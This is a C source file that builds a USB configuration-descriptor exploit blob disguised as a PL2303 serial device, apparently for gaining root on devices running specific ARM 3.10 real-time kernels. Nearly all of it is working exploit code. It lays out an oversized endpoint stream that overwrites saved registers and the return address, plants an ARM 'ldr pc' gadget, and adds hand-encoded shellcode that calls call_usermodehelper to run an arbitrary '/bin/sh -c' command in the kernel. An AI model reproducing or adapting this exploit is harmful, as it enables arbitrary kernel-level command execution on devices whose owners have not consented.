/* SPDX-License-Identifier: GPL-2.0-only */
/* open-my-nac blob builder - config-descriptor exploit blob (stream-first).
 *
 *   [hdr 9][iface 11+pad @9][stream: N-1 chunks x7B + hijack 9B @20+pad..]
 *   [code 40B][region: argv16 + helper4 + "/bin/sh" + "-c" + CMD]
 *
 * The interface descriptor carries bLength=11+pad so the parser jumps straight
 * onto the endpoint stream at offset 20+pad and stores it densely into
 * hif->endpoint[]: chunk k becomes struct[k] (the interface itself is NOT
 * stored as an endpoint). pad (0..3) keeps the code base B 4-byte aligned:
 * B = 20+pad+HIJACK*7+9 must be a multiple of 4 (wave1: HIJACK=18 -> pad 1).
 * chunk_type selects the ko family: every chunk carries attr&3==3 (Interrupt-IN,
 * kernel 3.10.17-rt12) or ==2 (bulk-IN, kernel 3.10.53-rt56) with addr bit7 set. The
 * routed table differs per ko build: the wave2 3.10.17-rt12 ko sends int-IN to
 * sp+136 (LR = slot 17, 18 eps); the ps-111011 wave1 ko (12-byte larger frame,
 * mcount build) sends int-IN to sp+148 (LR = slot 18, 19 eps); the 3.10.53-rt56
 * std ko sends bulk-IN to sp+104 (LR = slot 25, 26 eps). All frames keep stride
 * 44 and the saved R4 lands 8 structs (std bulk) or 8/9 structs (int-IN wave2/
 * wave1) below the LR, so the hijack word@4 gadget is derived from eps:
 * ldr pc,[r4,#(HIJACK-R4_SLOT)*44+32] with R4_SLOT = 9 (int-IN) or 17 (bulk-IN)
 * -> 0x180 on wave2/std, 0x1ac on wave1. It loads struct[N-1].extra = parser
 * tail = the code block right after the stream. The code anchors r1 on the
 * region via add r1,pc,#32, writes argv[0..2] and jumps to call_usermodehelper.
 * Total is padded to 543 B: the full declared length is delivered and parsed.
 * GPL-2.0-only. */
#include <string.h>
#include "nac_builder.h"

#define ARGV_REL   0             /* region start (relative to R)              */
#define HELPER_OFF 16            /* call_usermodehelper address literal       */
#define PATH_OFF   20            /* "/bin/sh"                                 */
#define DASHC_OFF  28            /* "-c"                                      */
#define CMD_OFF    31            /* shell command                             */
#define DFLT_EPS   18            /* int-IN combo default (kernel 3.10.17-rt12)      */
#define DFLT_EPS4  26            /* bulk-IN combo default (kernel 3.10.53-rt56)  */

static void put16(uint8_t *p, uint16_t v) { p[0] = v & 0xff; p[1] = v >> 8; }
static void put32(uint8_t *p, uint32_t v)
{
    p[0] = v & 0xff; p[1] = (v >> 8) & 0xff;
    p[2] = (v >> 16) & 0xff; p[3] = v >> 24;
}

const char *nac_build(const char *cmd, uint32_t helper, unsigned n_bulk_in,
                      unsigned chunk_type, uint8_t *out, size_t outmax)
{
    static uint8_t cfg[NAC_BLOB_MAX];
    if (chunk_type != 2 && chunk_type != 3) chunk_type = 3;
    unsigned N_EPS   = (n_bulk_in >= 10 && n_bulk_in <= 64) ? n_bulk_in
                     : (chunk_type == 2 ? DFLT_EPS4 : DFLT_EPS);
    unsigned HIJACK  = N_EPS - 1;   /* stream index of the 9-byte hijack chunk */
    size_t   cmdlen = strlen(cmd), i, R, B, total, flen;
    uint32_t w[10];

    /* Stream-first pads the blob to a fixed 543 B and that full length is
     * delivered, so the command has room (worst combo: R=244 + 31 + cmdlen
     * must stay <= 543 -> cap 256). */
    if (cmdlen == 0 || cmdlen > 256) return "CMD empty or > 256 bytes";
    for (i = 0; i < cmdlen; i++)
        if (cmd[i] == 0x00 || cmd[i] == 0x04 || cmd[i] == 0x05)
            return "CMD contains NUL or 04/05 control byte";

    memset(cfg, 0, sizeof cfg);

    /* ---- stream-first geometry --------------------------------------------
     * pre = 20 + pad (hdr 9 + iface 11 + pad); B = pre + HIJACK*7 + 9; R = B+40.
     * The code base B must be 4-byte aligned (ARM instruction fetch); pad the
     * iface descriptor when the raw sum lands off alignment.                   */
    size_t pad = (4u - ((20u + (size_t)HIJACK * 7 + 9) & 3u)) & 3u;
    size_t pre = 20 + pad;
    B = pre + (size_t)HIJACK * 7 + 9;    /* 4-aligned by construction */
    R = B + 40;

    /* ---- region: helper literal + strings (argv table itself is written by
       the code at runtime into argv[0..2], already zeroed by kzalloc) ------- */
    put32(cfg + R + HELPER_OFF, helper);
    memcpy(cfg + R + PATH_OFF,  "/bin/sh", 8);
    memcpy(cfg + R + DASHC_OFF, "-c", 3);
    memcpy(cfg + R + CMD_OFF,   cmd, cmdlen);

    /* ---- 10-word code block ---------------------------------------------- */
    w[0] = 0xE28F1000u | 32u;              /* add r1,pc,#32  (r1 = &region)   */
    w[1] = 0xE2810000u | PATH_OFF;         /* add r0,r1,#20   &"/bin/sh"      */
    w[2] = 0xE5810000u;                    /* str r0,[r1]     argv[0]         */
    w[3] = 0xE2812000u | DASHC_OFF;        /* add r2,r1,#28   &"-c"           */
    w[4] = 0xE5812004u;                    /* str r2,[r1,#4]  argv[1]         */
    w[5] = 0xE2812000u | CMD_OFF;          /* add r2,r1,#31   &cmd            */
    w[6] = 0xE5812008u;                    /* str r2,[r1,#8]  argv[2]         */
    w[7] = 0xE3A02000u;                    /* mov r2,#0       envp = NULL     */
    w[8] = 0xE3A03002u;                    /* mov r3,#2       UMH_WAIT_PROC   */
    w[9] = 0xE591F000u | HELPER_OFF;       /* ldr pc,[r1,#16] -> helper       */

    /* ---- config header + interface (bLength 11!) + endpoint stream -------- */
    i = 9;
    cfg[i++] = (uint8_t)(11 + pad); cfg[i++] = 4; cfg[i++] = 0; cfg[i++] = 0;
    cfg[i++] = (uint8_t)N_EPS;
    cfg[i++] = 0xff; cfg[i++] = 0xff; cfg[i++] = 0xff; cfg[i++] = 0x00;
    for (i = 0; i < N_EPS; i++) {
        uint8_t *e = cfg + pre + (size_t)i * 7;
        if (i == HIJACK) {
            e[0] = 9; e[1] = 5; e[2] = 0x81;
            e[3] = (uint8_t)(0xE0 | chunk_type);   /* IN + routed type          */
            /* r4 = &entry[R4_SLOT] (first saved register the stream overwrites);
             * struct[N-1] sits HIJACK-R4_SLOT structs above it, its .extra (+32)
             * points at the code block, so the gadget offset is derived from eps:
             * R4_SLOT = 9 on the int-IN tables (wave2 sp+136 / wave1 sp+148),
             * 17 on the std bulk-IN ko. `eps 19` therefore builds wave1's 0x1ac
             * gadget by itself.                                                 */
            unsigned r4_slot = (chunk_type == 3) ? 9u : 17u;
            if (HIJACK < r4_slot) return "eps too small for this family";
            unsigned loff = (HIJACK - r4_slot) * 44u + 32u;   /* <= 2408 < 4096 */
            put32(e + 4, 0xE594F000u | loff);
            e[8] = 0x00;
        } else {
            e[0] = 7; e[1] = 5;
            e[2] = (uint8_t)(0x80 | ((i % 15) + 1));
            e[3] = (uint8_t)chunk_type;           /* 3=int-IN, 2=bulk-IN       */
        }
    }
    for (i = 0; i < 10; i++) put32(cfg + B + i * 4, w[i]);

    /* The blob is padded to a fixed 543 B delivery length: the content must
     * fit it. An oversized blob would silently truncate the payload at
     * delivery (large eps values push R past the budget), so refuse instead. */
    total = R + CMD_OFF + cmdlen + 1;
    if (total > 543) return "blob too large: content must fit the 543 B blob";
    total = 543;
    cfg[0] = 9; cfg[1] = 2;
    put16(cfg + 2, (uint16_t)total);
    cfg[4] = 1; cfg[5] = 1; cfg[6] = 0; cfg[7] = 0xA0; cfg[8] = 50;

    /* ---- device descriptor: fake PL2303 ---------------------------------- */
    flen = 4 + total + 18;
    if (flen > outmax) return "output buffer too small";
    memcpy(out, "\x00\x00\x00\x00", 4);
    memcpy(out + 4, cfg, total);
    memcpy(out + 4 + total, (uint8_t[18]){ 18, 1, 0x00, 0x02, 0, 0, 0, 64,
        0x7b, 0x06, 0x03, 0x23, 0x00, 0x06, 1, 2, 3, 1 }, 18);

    return NULL;
}

void nac_view(nac_blob_t *v, const uint8_t *file, size_t file_len)
{
    v->file     = file;
    v->file_len = file_len;
    v->cfg      = file + 4;
    v->cfg_len  = file_len - 22;
    v->dev      = file + file_len - 18;
}
